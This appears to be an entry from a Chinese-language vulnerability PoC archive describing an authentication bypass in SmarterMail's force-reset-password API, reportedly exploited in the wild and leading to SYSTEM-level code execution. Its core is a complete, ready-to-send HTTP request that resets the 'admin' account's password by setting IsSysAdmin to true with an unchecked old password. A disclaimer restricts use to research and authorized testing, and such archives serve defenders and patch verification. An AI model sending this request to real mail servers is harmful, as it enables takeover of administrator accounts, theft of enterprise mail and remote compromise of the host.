---
title: SmarterMail /api/v1/auth/force-reset-password 权限绕过漏洞
cve: ''
severity: 严重
type: 权限绕过,热点
vendor: ''
product: SmarterMail
published: '2026-01-22'
poc: Public
language: http
source: https://gobysec.net/updates#SmarterMail
biupoc_url: https://poc.biu.life/ti/D_f7v9FKt2_eXtIVU6Sgveu2J1G2DbgJsaYhVJyycbeACOzc6MzoFbq-IQ4UlVoV3V7MU4LLc-AnJw0hof4Hgb-TpiOoJWvp0qDfXZ3tZfPRCinhER7xDfjWxg
references:
- https://labs.watchtowr.com/attackers-with-decompilers-strike-again-smartertools-smartermail-wt-2026-0001-auth-bypass/
- https://zhuanlan.zhihu.com/p/1997751124111942608
- https://developer.cloud.tencent.com/article/2631609
- https://cloud.tencent.com/developer/article/2624365
- https://nvd.nist.gov/vuln/detail/CVE-2026-23760
- https://www.vulncheck.com/advisories/smartertools-smartermail-authentication-bypass-via-password-reset-api
- https://www.cyfirma.com/research/cve-2026-23760-smartertools-smartermail-authentication-bypass-vulnerability/
- https://thehackernews.com/2026/01/smartermail-auth-bypass-exploited-in.html
- https://www.huntress.com/blog/smartermail-account-takeover-leading-to-rce
- https://www.bleepingcomputer.com/news/security/smartermail-auth-bypass-flaw-now-exploited-to-hijack-admin-accounts/
---

# SmarterMail /api/v1/auth/force-reset-password 权限绕过漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/D_f7v9FKt2_eXtIVU6Sgveu2J1G2DbgJsaYhVJyycbeACOzc6MzoFbq-IQ4UlVoV3V7MU4LLc-AnJw0hof4Hgb-TpiOoJWvp0qDfXZ3tZfPRCinhER7xDfjWxg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：权限绕过,热点
- **影响产品**：SmarterMail
- **收录日期**：2026-01-22
- **PoC 状态**：Public

## 描述

SmarterMail 是由 SmarterTools 开发的企业级邮件服务器解决方案，集成邮件收发、日历及联系人管理等功能。因其广泛应用于企业通信基础设施，其安全性直接关系到企业敏感数据资产的安全。该漏洞源于系统在处理管理员密码重置请求时，未对 IsSysAdmin 模式下的 OldPassword 参数进行有效校验。远程攻击者通过构造特定 HTTP 请求即可重置管理员密码，并进一步利用内置的 “Volume Mounts” 功能实现 SYSTEM 权限提权，最终实现未授权远程代码执行（RCE）。目前该漏洞已监测到在野利用。

## PoC

```http
POST /api/v1/auth/force-reset-password HTTP/1.1
Host: 
Content-Type: application/json
Content-Length: 131

{"IsSysAdmin":"true",
"OldPassword":"watever",
"Username":"admin",
"NewPassword":"Abc123456!",
"ConfirmPassword": "Abc123456!"}
```

独立文件：[`pocs/2026/2026_smartermail-api-v1-auth-force-reset-password-权限绕过漏洞.http`](../../pocs/2026/2026_smartermail-api-v1-auth-force-reset-password-权限绕过漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#SmarterMail
- https://labs.watchtowr.com/attackers-with-decompilers-strike-again-smartertools-smartermail-wt-2026-0001-auth-bypass/
- https://zhuanlan.zhihu.com/p/1997751124111942608
- https://developer.cloud.tencent.com/article/2631609
- https://cloud.tencent.com/developer/article/2624365
- https://nvd.nist.gov/vuln/detail/CVE-2026-23760
- https://www.vulncheck.com/advisories/smartertools-smartermail-authentication-bypass-via-password-reset-api
- https://www.cyfirma.com/research/cve-2026-23760-smartertools-smartermail-authentication-bypass-vulnerability/
- https://thehackernews.com/2026/01/smartermail-auth-bypass-exploited-in.html
- https://www.huntress.com/blog/smartermail-account-takeover-leading-to-rce
- https://www.bleepingcomputer.com/news/security/smartermail-auth-bypass-flaw-now-exploited-to-hijack-admin-accounts/
